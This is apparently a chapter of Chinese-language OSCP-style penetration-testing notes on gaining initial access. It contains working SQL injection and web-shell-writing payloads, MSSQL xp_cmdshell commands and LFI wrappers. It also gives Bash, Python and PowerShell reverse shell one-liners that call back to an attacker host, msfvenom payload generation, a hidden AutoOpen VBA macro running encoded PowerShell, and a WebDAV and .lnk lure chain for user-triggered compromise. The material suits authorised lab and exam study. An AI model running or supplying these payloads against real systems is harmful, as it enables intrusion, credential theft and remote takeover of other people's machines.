# 2. 初始存取：從攻擊面取得第一個 shell

<a id="sec-2"></a>

## 2.0 初始存取決策卡

```text
完整枚舉 → 服務/功能/credentials 線索
  ├─ 已知 credentials → SSH / SMB / WinRM / RDP / DB
  ├─ anonymous / 可寫 → SMB / FTP / NFS / Web share → loot / config / key
  ├─ 版本或設定弱點 → 最小 PoC → command / shell
  ├─ Web 功能 → 2.2 Web 初始存取
  └─ 使用者互動 → 2.4 Client-side 初始存取
```

初始存取要拿到可用權限或第一個 shell。找到漏洞還不夠。每條路徑都先確認身份、權限、執行條件與 callback，再深入利用。

## 2.1 非 Web 初始存取

| 枚舉線索 | 最小確認 | 下一條主線 |
| :--- | :--- | :--- |
| 已知帳密 / 私鑰 | 服務、domain/local context、權限 | SSH、SMB、WinRM、RDP、DB，細節看 [03](03-credentials.md) |
| SMB / FTP / NFS anonymous 或可寫 | 可讀檔案、可寫路徑、檔案是否進入 Web root 或執行流程 | loot、config、SSH key、Web 初始存取 |
| SNMP / metadata 洩漏 | users、process args、route、credentials | 回到對應服務驗證，不把資訊洩漏當成 shell |
| 服務版本或設定弱點 | exact version、必要權限、PoC 前提 | 最小 command / shell，再記錄已驗證條件 |

有帳密只代表有一個待驗證的入口。每個服務的登入與權限分開確認。SSH/WinRM 登入成功後，回到本機枚舉。SMB/FTP/NFS 先看檔案回收與可寫路徑。

## 2.2 Web 初始存取

### 2.2.1 Web 線索決策卡

| 看到的線索 | 最小確認 | 下一條主線 |
| :--- | :--- | :--- |
| Login / admin | method、錯誤差異、session、role、預設帳密 | credential reuse、功能列舉、upload/import |
| Upload / import | 副檔名、MIME、magic bytes、儲存路徑、解析方式 | web shell、template、config |
| page/file/path 參數 | traversal、wrapper、讀檔範圍、錯誤差異 | source/config、log、SSH key、RCE |
| Search / ping / diagnostic | 分隔符、換行、編碼、輸出 | id/whoami/ping → shell |
| Template 表達式 | engine、escaping、context | SSTI → 最小 command |
| 輸入會被管理員／bot 閱讀 | stored/reflected context、cookie/CSRF、實際觸發者 | XSS → 高權限功能或 credential/session |
| .git / backup / listing | config、DB dump、commit、old source | grep secrets → login |
| JS / API / hidden route | endpoint、HTTP method、參數、token、角色檢查 | 固定 request，再精準 fuzz |

01 已完成技術棧、base path、CMS/framework、目錄/API/vhost 與 wordlist discovery。本章從已知的 login、參數、上傳、檔案或 plugin 線索開始，直接驗證是否能取得 credentials、command execution 或 shell。

字典總表與 discovery 的放大順序放在 [01. 枚舉：Web wordlist 使用順序](01-enumeration.md#web-wordlist)。本章只處理 initial-access 線索帶出的精準 fuzz。先從首頁、JS、表單、API 或已知 base path 取得候選，再選對應字典。

### 2.2.2 精準 fuzz 與失敗分支

```text
全部 200/302 → 先建立不存在路徑 baseline，過濾 size/words/lines
全部 404 → 先確認 01 找到的 URL base、Host header 與已知副檔名
只找到空目錄 → 回到該功能的 request/JS/API，不要盲目放大字典
找到 .git/backup → 先下載與 source review，不要繼續盲掃
找到登入頁 → 先看錯誤差異、session、role、功能，不要立刻大規模爆破
已知路徑無效 → 確認 base path/Host → 回到 01. 枚舉
拿到 config → 先讀 credentials、DB、secret、include path，再測服務
有 command output → 先固定 id/whoami，再處理 callback 與穩定 shell
```

路徑、Host 或 base path 需要重新確認時，回到 [01. 枚舉](01-enumeration.md#sec-1)。

### 2.2.3 .git / backup

```bash
# 確認 Git HEAD 是否可直接讀取
curl -i http://<IP>/.git/HEAD
# 查看暴露的 Git 設定
curl -i http://<IP>/.git/config
# 下載暴露的 Git repository
git-dumper http://<IP>/.git/ loot/repo
# 進入下載的 repository
cd loot/repo
# 查看所有 commit 歷史
git log --all --oneline
# 搜尋目前版本的敏感字串
git grep -inE 'pass|pwd|secret|token|key|database|user'
# 搜尋所有歷史 commit 的敏感字串
git grep -inE 'pass|secret|token|key' $(git rev-list --all)
```

檢查 old、bak、zip、tar、sql、env、config、Web.config、settings.py、wp-config.php。舊 commit 很可能含目前版本已刪除的密碼或 hidden route。

### 2.2.4 LFI / path traversal

```text
先讀：/etc/passwd、Windows 已知檔案
再讀：source、config、log、環境變數、SSH key
最後判斷：wrapper、log poisoning、session、可控檔案是否能變成 RCE
```

PHP source 可嘗試：

```text
?page=php://filter/convert.base64-encode/resource=index.php
?page=php://filter/convert.base64-encode/resource=config.php
```

直接請求 config.php 只得到空白時，先不要排除檔案。用 source wrapper 取得內容，再搜尋 DB credentials、secret、include path 和管理員帳號。

### 2.2.5 Upload

```text
副檔名 → MIME → magic bytes → 儲存路徑 → 解析規則 → 執行權限
```

先上傳只會輸出 id 或 whoami 的最小檔案，分開確認「檔案能上傳」和「檔案會被解析」。雙副檔名、大小寫、MIME spoofing 要等觀察到對應檢查邏輯後再測。檔案只能下載時，轉看 parser、template 或 path traversal。

### 2.2.6 SQLi / command injection

```text
SQLi：固定 request → quote/comment → DBMS → column/顯示位
  → union/error/boolean/time → schema/data/credentials → 權限 → RCE 前提
Command：分隔符/編碼 → id/whoami → hostname/network → 讀檔 → shell
```

#### 檢測與 authentication bypass

用 Burp Repeater 固定 request，先保留正常 response 作 baseline，再逐步測 quote、括號、註解與條件差異。不要把登入成功直接當成高權限；登入後仍要確認 session、role 與可用功能。

```text
' OR '1'='1
' OR 1=1-- -
admin'-- -
" OR 1=1#
```

常見判斷順序是：錯誤/長度/狀態碼差異 → boolean true/false 差異 → time delay。常見 DBMS probe 包括 MySQL `SLEEP(5)`、MSSQL `WAITFOR DELAY '0:0:5'`；時間差只是線索，還要用可重複的 true/false 或結果確認。

#### 手動 Union-based 流程（以 MySQL 為例）

1. **找欄位數**：從 `ORDER BY 1` 逐步增加，直到錯誤；欄位很多時用二元搜尋縮小範圍。
2. **找顯示位**：用相同欄位數的 `UNION SELECT` 放入可辨識數字，觀察哪些欄位回到頁面。
3. **讀資料庫資訊**：先取 DB user、database、version，再查 table、column，最後才讀目標資料。

```sql
-- 以下假設查詢有 4 個欄位；依 response 調整數量與註解格式
' ORDER BY 1-- -
' UNION SELECT 1,2,3,4-- -

-- 先確認 DB 身份與版本
' UNION SELECT 1,USER(),DATABASE(),VERSION()-- -

-- 讀目前 database 的 table
' UNION SELECT 1,2,GROUP_CONCAT(table_name),4
  FROM information_schema.tables
  WHERE table_schema=DATABASE()-- -

-- 讀 users table 的欄位
' UNION SELECT 1,2,GROUP_CONCAT(column_name),4
  FROM information_schema.columns
  WHERE table_schema=DATABASE() AND table_name='users'-- -

-- 依已知欄位讀帳密或 token
' UNION SELECT 1,username,password,4 FROM users-- -
```

若 UNION 結果不會顯示在頁面，改測 error-based、boolean-based 或 time-based；若只看到錯誤，先判斷輸入位置、字串/數字 context、括號與 comment 是否正確。每次只改一個變因並記錄 response 差異。

#### 從 SQLi 到 RCE 的前提

SQLi 本身不代表 command execution。先取資料與 credentials；只有確認資料庫權限、檔案路徑或 DB feature 後，才測 RCE。

| DBMS / 路徑 | 必要前提 | 最小確認 |
| :--- | :--- | :--- |
| MySQL `INTO OUTFILE` | `FILE` privilege、DB process 可寫、已知絕對路徑且該路徑會被 Web server 解析 | 先寫入無害檔案，再以 HTTP 確認檔案是否存在 |
| MSSQL `xp_cmdshell` | 通常需要 `sysadmin` 或足夠的 server 權限 | 先查 role/config，再用 `whoami` 確認執行身份 |
| DB credentials | 帳密、連線位置與 authentication mode | 用原生 client / `impacket-mssqlclient` 重新驗證 |

```sql
-- MySQL：只有在 FILE、絕對路徑與 Web root 都已確認後才考慮
' UNION SELECT "<?php system($_GET['cmd']); ?>",NULL,NULL,NULL
  INTO OUTFILE '/var/www/html/shell.php'-- -

-- MSSQL：先確認權限，再逐步開啟並驗證 xp_cmdshell
EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;
EXEC xp_cmdshell 'whoami';
```

已知 MSSQL credentials 時，直接用 client 比從 Web 端盲猜更快：

```bash
impacket-mssqlclient '<DOMAIN>/<USER>:<PASSWORD>@<IP>' -windows-auth
# 連線後依 client help 使用 enable_xp_cmdshell，再以 xp_cmdshell whoami 驗證
```

`INTO OUTFILE` 可能因權限、`secure_file_priv`、DB 與 Web server 分離或路徑錯誤而失敗；`xp_cmdshell` 也可能被停用或受權限限制。失敗時回到 schema、credentials、linked server 與應用程式其他入口，不要把一次 RCE 失敗當成 SQLi 無效。

### 2.2.7 CMS / plugin initial-access triage

CMS、framework 與 plugin 的版本/路徑由 01 確認後，本章只處理「這個 finding 能否變成初始存取」：

```text
已確認 CMS/plugin 版本
  → 讀 PoC 的版本、路徑、權限與必要設定
  → 先測 login/config/功能差異
  → 用最小 command 或檔案 probe 驗證
  → 成立後才送 reverse shell 或建立穩定 session
```

WordPress 優先從 `wp-config.php`、plugin/theme 設定、管理員帳號與已知 plugin 功能找 credentials 或可執行點。Drupal、Joomla、ASP.NET、Tomcat 依實際模組與版本選擇 PoC。scanner finding 還需要手動確認。

### 2.2.8 SSTI 的最小驗證

先測算式，不要一開始就貼完整 RCE payload：

```text
{{7*7}}
${7*7}
```

輸出為 `49` 只能說明輸入可能進入 template engine。還要確認 engine、escaping 與輸入 context，再選對應的最小 command 測試。

### 2.2.9 Public exploit：先找前提差異

只有 product/version 相同還不夠。先從 exploit 中找 path、auth/role、OS/architecture、必要設定、
hard-coded target 和 success check。

```bash
searchsploit '<PRODUCT> <VERSION>'
searchsploit --www '<PRODUCT> <VERSION>'
searchsploit -x <EDB_ID>
searchsploit -m <EDB_ID>

# 對本機 exploit database 放寬一次版本，再自己檢查 affected range
searchsploit '<PRODUCT>'
```

當下不要問「還有哪個 PoC」，先問：

```text
我的 request/path 和 PoC 一樣嗎？
這條路徑需要登入、特定 role、plugin/module 或設定嗎？
PoC 的版本比對是 banner、package 版本還是 build number？
它真的驗證 command execution，還是只把 HTTP 200 當 success？
最小 payload 換成 id/whoami 後還成立嗎？
```

只有 exploit 失敗、但版本與功能前提都符合時，才進入修 PoC、dependency、compile target、
offset、bad character 或 payload delivery。如果功能前提根本沒驗證，回到枚舉。

<a id="shell-delivery-handler"></a>

## 2.3 Shell delivery 與 handler

### Listener：rlwrap 與 Penelope

```bash
# 輕量 listener；rlwrap 提供本機 readline/history，不會替遠端 shell 建立 PTY
rlwrap -cAr nc -lvnp <PORT>

# Penelope listener；-O 為 OSCP-safe，-a 顯示可直接貼上的 payload
penelope -O -p <PORT> -a
# VPN 或多介面時綁定指定 Kali IP
penelope -O -i <KALI_IP> -p <PORT> -a
# 不需要保存 session log 時
penelope -O -p <PORT> -a --no-log
```

`rlwrap` 適合快速接 shell；Penelope 會管理多個 session、做 shell upgrade、記錄活動與協助檔案傳輸。收到連線後可在主選單使用：

```text
sessions             # 列出 session
interact <N>         # 進入指定 session；也可用 i <N>
upgrade              # 未自動升級時，嘗試升級成 PTY
payloads             # 顯示目前 listener 對應的 reverse-shell payload
exec <COMMAND>       # 以短 command 驗證 command execution
F12                  # 從 PTY session detach，回到 Penelope 主選單
```

PTY session 用 `F12` 回主選單；Readline session 用 `Ctrl+D`，raw session 用 `Ctrl+C`。若只要最小依賴或需要保留可預測的普通 `nc` 行為，回到 `rlwrap + nc`。Penelope 的 Windows 支援與 readline/PTY 行為依版本及目標 shell 而異，長 command 限制見下方說明。

反向連線前確認 LHOST、listener、出口 port、shell 執行權。

### Linux Reverse Shell 升級成完整互動式終端

```bash
# 目標
python3 -c 'import pty;pty.spawn("/bin/bash")'
# fallback：python -c 'import pty;pty.spawn("/bin/bash")' 或 script -qc /bin/bash /dev/null
export TERM=xterm SHELL=/bin/bash

# Kali：Ctrl+Z 後
stty raw -echo; fg

# 回到目標；必要時先 reset
stty rows <ROWS> columns <COLS>
tty; id
```

Kali 先用 `stty size` 取得 `<ROWS> <COLS>`。`rlwrap` 只有 readline/history，不能取代遠端 PTY。

### Reverse shell one-liners

先用 `id`／`whoami` 確認 command execution，再替換 `<IP>`／`<PORT>`。也可用 [revshells.com](https://www.revshells.com/) 依目標 shell 產生 payload。

```bash
# Linux Bash
bash -c 'bash -i >& /dev/tcp/<IP>/<PORT> 0>&1'

# Linux Python 3
python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("<IP>",<PORT>));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'
```

```powershell
# Windows PowerShell
powershell -c "$client = New-Object System.Net.Sockets.TCPClient('<IP>',<PORT>);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2  = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
```

需要 Windows executable payload 時：

```bash
msfvenom -p windows/x64/shell_reverse_tcp \
  LHOST=<KALI_IF> LPORT=<PORT> -f exe -o shell.exe
```

Linux 的 Bash one-liner 需要目標使用 Bash 且支援 `/dev/tcp`；不成立時改用 Python，或先上傳 script 再以短 command 執行。Windows 長 PowerShell command 可能受 shell／wrapper 長度限制，失敗時使用 `scripts/pwsh-revshell.py` 產生 command 或改用檔案傳輸。

### Windows reverse shell：Penelope 長 command 限制

Windows `cmd.exe` 互動模式的 `MAX_CMD_PROMPT_LEN = 335`；`exec` 加入 wrapper 後可用長度可能更短。

```text
短 command       → Penelope readline 可用
長 one-liner     → 可能被 335 字元限制擋下
長 script/payload → 先上傳檔案，再用短 command 執行
仍然失敗         → 改用 nc/ncat 接收，或拆成多個 command
```

版本更新後限制可能改變；長 command 優先改成上傳 script 或普通 `nc/ncat`。

## 2.4 Client-side 初始存取：只有目標互動時才走

這條路徑需要明確的使用者互動或題目情境。它不屬於一般 Web 枚舉，也不和 LLMNR/NBNS/mDNS poisoning 綁在一起。

```text
產生 payload → WebDAV/share → .library-ms 或文件引導開啟
→ 使用者點擊 .lnk / 開檔 → listener 收 shell
→ whoami / hostname / ipconfig → 回收 credentials
```

```bash
# 使用 repo helper 產生 PowerShell reverse-shell one-liner
python3 scripts/pwsh-revshell.py --lhost <KALI_IP> --lport <PORT>
# 只在題目確實需要 WebDAV 時啟動服務
mkdir -p /tmp/webdav
wsgidav --host=0.0.0.0 --port=80 --root=/tmp/webdav --auth=anonymous
# listener
rlwrap -cAr nc -lvnp <PORT>
```

`.library-ms` 需要把 URL 指向你的 WebDAV server。`.lnk` 則指向可執行的 PowerShell/cmd payload。收到 shell 後先確認身份與主機。client-side 路徑先不加入持久化或不必要的繞過。

### Office macro

只有題目明確存在開檔互動時才準備 macro。先確認檔案格式：`.docx` 不能保存 VBA，
Word 要用 `.docm`／舊式 `.doc`；Excel 用 `.xlsm`。下面的 `AutoOpen` 是 Word 範例，
Excel 要改用 workbook open event。PowerShell `-EncodedCommand` 的原文要以
UTF-16LE 編碼，不是 UTF-8。

```vba
Sub AutoOpen()
    Dim cmd As String
    cmd = "powershell -NoP -NonI -W Hidden -EncodedCommand <BASE64>"
    Shell cmd, vbHide
End Sub
```

```bash
# 將已確認可執行的 PowerShell command 轉成 EncodedCommand
printf '%s' '<POWERSHELL_COMMAND>' | iconv -t UTF-16LE | base64 -w 0
```

先用能留下 proof file 或短 callback 的 command 測試 macro 是否執行，再換正式 payload。
文件、WebDAV、`.library-ms` 與 `.lnk` 是一條完整互動鏈，缺少「使用者會開啟」這個前提就不走。

## 2.5 Payload 被擋時

先換 payload 形態與傳輸方式，不把時間花在複雜規避鏈：

```text
下載被擋 → 換 SMB / HTTP / certutil / PowerShell download
檔案落地被擋 → 改短 PowerShell、web shell、LoLBin 或 command-only PoC
一行太長 → 上傳 script，以短 command 執行
callback 沒回來 → 先讓 command 寫檔或送 ICMP/DNS probe，分清 RCE 與網路問題
```

- 優先保留能說明、能重現的 payload；先證明 `whoami`／`id`，再處理 shell。
- 不把考試或客戶環境的檔案上傳到 VirusTotal 等外部服務。
- 不為了拿 shell 加入 persistence、Run key、service、PPID spoofing 等無關動作。
- payload 變形仍要記錄原始 command、編碼方式與落地路徑，報告才重現得出來。
